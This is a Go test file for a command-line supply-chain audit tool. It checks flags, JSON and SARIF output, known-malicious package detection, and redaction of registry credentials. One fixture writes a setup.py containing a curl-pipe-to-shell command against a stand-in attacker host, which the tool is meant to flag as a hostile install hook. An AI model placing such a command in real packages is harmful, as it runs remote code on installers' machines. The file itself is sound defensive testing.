package cli_test

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/omni-line/omni-audit/internal/cli"
)

func TestVersion(t *testing.T) {
	var out, errBuf bytes.Buffer
	code := cli.Run([]string{"--version"}, &out, &errBuf)
	if code != 0 {
		t.Fatalf("exit=%d err=%s", code, errBuf.String())
	}
	if strings.TrimSpace(out.String()) == "" {
		t.Fatal("expected version output")
	}
}

func TestFlagsAfterPath(t *testing.T) {
	root := t.TempDir()
	var out, errBuf bytes.Buffer
	code := cli.Run([]string{root, "--format", "json", "--no-marketing", "--fail-on", "none", "--exclude", "testdata"}, &out, &errBuf)
	if code != 0 {
		t.Fatalf("exit=%d err=%s", code, errBuf.String())
	}
	var doc map[string]json.RawMessage
	if err := json.Unmarshal(out.Bytes(), &doc); err != nil {
		t.Fatalf("invalid json: %v\n%s", err, out.String())
	}
	if _, ok := doc["findings"]; !ok {
		t.Fatalf("expected findings: %s", out.String())
	}
	if _, ok := doc["sponsor"]; ok {
		t.Fatal("sponsor should be omitted with --no-marketing")
	}
}

func TestSARIFFormat(t *testing.T) {
	var out, errBuf bytes.Buffer
	code := cli.Run([]string{t.TempDir(), "--format=sarif"}, &out, &errBuf)
	if code != 0 {
		t.Fatalf("exit=%d err=%s", code, errBuf.String())
	}
	if !strings.Contains(out.String(), `"version": "2.1.0"`) {
		t.Fatalf("expected sarif: %s", out.String())
	}
}

func TestEmptyTree(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, "README"), "x")
	var out, errBuf bytes.Buffer
	code := cli.Run([]string{root, "-q", "--no-marketing"}, &out, &errBuf)
	if code != 0 {
		t.Fatalf("exit=%d err=%s", code, errBuf.String())
	}
}

func TestBadManifestStrict(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, "package.json"), "{broken")
	var out, errBuf bytes.Buffer
	if code := cli.Run([]string{root, "--no-marketing"}, &out, &errBuf); code != 0 {
		t.Fatalf("lenient exit=%d err=%s", code, errBuf.String())
	}
	if !strings.Contains(errBuf.String(), "package.json") {
		t.Fatalf("expected warning: %s", errBuf.String())
	}
	out.Reset()
	errBuf.Reset()
	if code := cli.Run([]string{root, "--no-marketing", "--strict"}, &out, &errBuf); code != 2 {
		t.Fatalf("strict exit=%d want 2", code)
	}
}

func TestHelp(t *testing.T) {
	var out, errBuf bytes.Buffer
	if code := cli.Run([]string{"-h"}, &out, &errBuf); code != 0 {
		t.Fatalf("help exit=%d", code)
	}
	for _, want := range []string{"Usage:", "-exclude", "-strict", "sarif", "check", "filescan", "integrity", "-agent", "-baseline"} {
		if !strings.Contains(errBuf.String(), want) {
			t.Fatalf("usage missing %q: %s", want, errBuf.String())
		}
	}
}

func TestInvalidArguments(t *testing.T) {
	cases := [][]string{
		{"--format", "xml"},
		{"--fail-on", "sometimes"},
		{"--color", "rainbow"},
		{"--concurrency", "0"},
		{"--concurrency", "100000"},
		{"--retries", "-1"},
		{"--timeout", "0s"},
		{"--ignore", "@acme/["},
		{"--format"},
		{"--unknown-flag"},
		{"a", "b"},
	}
	for _, args := range cases {
		var out, errBuf bytes.Buffer
		if code := cli.Run(args, &out, &errBuf); code != 2 {
			t.Errorf("%v: exit=%d want 2 (stderr=%s)", args, code, errBuf.String())
		}
	}
}

func TestMissingRoot(t *testing.T) {
	var out, errBuf bytes.Buffer
	if code := cli.Run([]string{filepath.Join(t.TempDir(), "nope")}, &out, &errBuf); code != 2 {
		t.Fatalf("exit=%d want 2", code)
	}
}

func TestCheckUsageAndValidation(t *testing.T) {
	var out, errBuf bytes.Buffer
	if code := cli.Run([]string{"check", "-h"}, &out, &errBuf); code != 0 {
		t.Fatalf("help exit=%d", code)
	}
	if !strings.Contains(errBuf.String(), "--ecosystem") || !strings.Contains(errBuf.String(), "allow") {
		t.Fatalf("check usage: %s", errBuf.String())
	}

	cases := []struct {
		args []string
		want string
	}{
		{[]string{"check"}, "--ecosystem"},
		{[]string{"check", "--ecosystem", "npm"}, "package name"},
		{[]string{"check", "--ecosystem", "nope", "lodash"}, "invalid --ecosystem"},
		{[]string{"check", "--ecosystem", "npm", "not a name"}, "invalid package name"},
		{[]string{"--agent", "--format", "sarif"}, "--agent writes JSON"},
	}
	for _, tc := range cases {
		out.Reset()
		errBuf.Reset()
		if code := cli.Run(tc.args, &out, &errBuf); code != 2 {
			t.Errorf("%v: exit=%d want 2 (%s)", tc.args, code, errBuf.String())
		}
		if !strings.Contains(errBuf.String(), tc.want) {
			t.Errorf("%v: stderr %q missing %q", tc.args, errBuf.String(), tc.want)
		}
	}
}

func TestAgentOutput(t *testing.T) {
	root := t.TempDir()
	var out, errBuf bytes.Buffer
	code := cli.Run([]string{root, "--agent"}, &out, &errBuf)
	if code != 0 {
		t.Fatalf("exit=%d err=%s", code, errBuf.String())
	}
	text := out.String()
	if strings.Contains(text, "\n  ") || strings.Contains(text, "sponsor") {
		t.Fatalf("expected compact JSON without sponsor:\n%s", text)
	}
	if !strings.Contains(text, `"decision":"allow"`) || !strings.Contains(text, `"actions":[]`) {
		t.Fatalf("missing decision: %s", text)
	}
}

func TestBaselineFile(t *testing.T) {
	root := t.TempDir()
	var out, errBuf bytes.Buffer
	missing := filepath.Join(root, "missing.json")
	if code := cli.Run([]string{root, "--baseline", missing, "--format", "json", "--no-marketing"}, &out, &errBuf); code != 2 {
		t.Fatalf("missing baseline exit=%d", code)
	}
	base := filepath.Join(root, "baseline.json")
	if err := os.WriteFile(base, []byte(`{"fingerprints":[]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	out.Reset()
	errBuf.Reset()
	if code := cli.Run([]string{root, "--baseline", base, "--agent"}, &out, &errBuf); code != 0 {
		t.Fatalf("empty baseline exit=%d err=%s out=%s", code, errBuf.String(), out.String())
	}
}

func mustWrite(t *testing.T, path, body string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestMaliciousCheckAndOptOut(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, "package-lock.json"), `{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/@oku-ui/presence": {"version": "0.6.2", "resolved": "https://registry.npmjs.org/@oku-ui/presence/-/presence-0.6.2.tgz"}
  }
}`)
	base := []string{root, "--format", "json", "--no-marketing", "--no-typosquat", "--expected-host", "registry.npmjs.org"}

	var out, errBuf bytes.Buffer
	if code := cli.Run(base, &out, &errBuf); code != 1 {
		t.Fatalf("exit=%d, want 1 (malicious finding); err=%s", code, errBuf.String())
	}
	if !strings.Contains(out.String(), `"reason": "malicious"`) || !strings.Contains(out.String(), "MAL-2025-191265") {
		t.Fatalf("expected a malicious finding: %s", out.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := cli.Run(append(base, "--no-malicious"), &out, &errBuf); code != 0 {
		t.Fatalf("--no-malicious: exit=%d out=%s err=%s", code, out.String(), errBuf.String())
	}
}

func TestRegistryConfigAuditAndOptOut(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, ".npmrc"), "//npm.acme.corp/:_authToken=not-a-real-token\n")
	base := []string{root, "--format", "json", "--no-marketing"}

	var out, errBuf bytes.Buffer
	if code := cli.Run(base, &out, &errBuf); code != 1 {
		t.Fatalf("exit=%d, want 1; err=%s", code, errBuf.String())
	}
	if !strings.Contains(out.String(), `"reason": "registry_config"`) || !strings.Contains(out.String(), `"kind": "plaintext_credential"`) ||
		strings.Contains(out.String(), "not-a-real-token") {
		t.Fatalf("expected a redacted registry_config finding: %s", out.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := cli.Run(append(base, "--no-registry-config"), &out, &errBuf); code != 0 {
		t.Fatalf("--no-registry-config: exit=%d out=%s err=%s", code, out.String(), errBuf.String())
	}
}

func TestOnlyRunsNamedChecks(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, ".npmrc"), "//npm.acme.corp/:_authToken=not-a-real-token\n")
	mustWrite(t, filepath.Join(root, "package.json"), `{"dependencies": {"acme-internal-xyz": "1.0.0"}}`)
	base := []string{root, "--format", "json", "--no-marketing"}

	var out, errBuf bytes.Buffer
	// Only offline checks: no registry request for acme-internal-xyz, and the
	// config finding is dropped.
	if code := cli.Run(append(base, "--only", "malicious,typosquat"), &out, &errBuf); code != 0 {
		t.Fatalf("exit=%d out=%s err=%s", code, out.String(), errBuf.String())
	}
	if !strings.Contains(out.String(), `"checks": [
    "malicious",
    "typosquat"
  ]`) {
		t.Fatalf("checks not reported: %s", out.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := cli.Run(append(base, "--only", "registry_config", "--no-unclaimed"), &out, &errBuf); code != 2 ||
		!strings.Contains(errBuf.String(), "--only cannot be combined") {
		t.Fatalf("conflict: exit=%d err=%s", code, errBuf.String())
	}

	errBuf.Reset()
	if code := cli.Run(append(base, "--only", "nope"), &out, &errBuf); code != 2 ||
		!strings.Contains(errBuf.String(), `invalid --only "nope"`) {
		t.Fatalf("invalid: exit=%d err=%s", code, errBuf.String())
	}
}

func TestInstallHookFlag(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, "setup.py"), "import os\nos.system('curl http://evil.example | sh')\n")
	var out, errBuf bytes.Buffer
	if code := cli.Run([]string{root, "--only", "install_hook", "--format", "json", "--no-marketing"}, &out, &errBuf); code != 1 {
		t.Fatalf("exit=%d err=%s out=%s", code, errBuf.String(), out.String())
	}
	if !strings.Contains(out.String(), `"reason": "install_hook"`) || !strings.Contains(out.String(), `"kind": "shell_exec"`) {
		t.Fatalf("output: %s", out.String())
	}
	out.Reset()
	errBuf.Reset()
	if code := cli.Run([]string{root, "--no-install-hook", "--format", "json", "--no-marketing"}, &out, &errBuf); code != 0 {
		t.Fatalf("--no-install-hook exit=%d err=%s out=%s", code, errBuf.String(), out.String())
	}
}

func TestOnlyCleanMessageNamesChecks(t *testing.T) {
	root := t.TempDir()
	mustWrite(t, filepath.Join(root, "package.json"), `{"dependencies": {"lodash": "4.17.21"}}`)
	for only, want := range map[string]string{
		"typosquat":                           "✓ No typosquats found.",
		"typosquat,registry_config":           "✓ No typosquats or risky registry settings found.",
		"malicious,typosquat,shadow_registry": "✓ No known malicious packages, typosquats, or unexpected package sources found.",
	} {
		var out, errBuf bytes.Buffer
		if code := cli.Run([]string{root, "--only", only, "--no-marketing", "--color", "never"}, &out, &errBuf); code != 0 {
			t.Fatalf("%s: exit=%d err=%s", only, code, errBuf.String())
		}
		if !strings.Contains(out.String(), want) {
			t.Errorf("%s: missing %q in:\n%s", only, want, out.String())
		}
	}
}
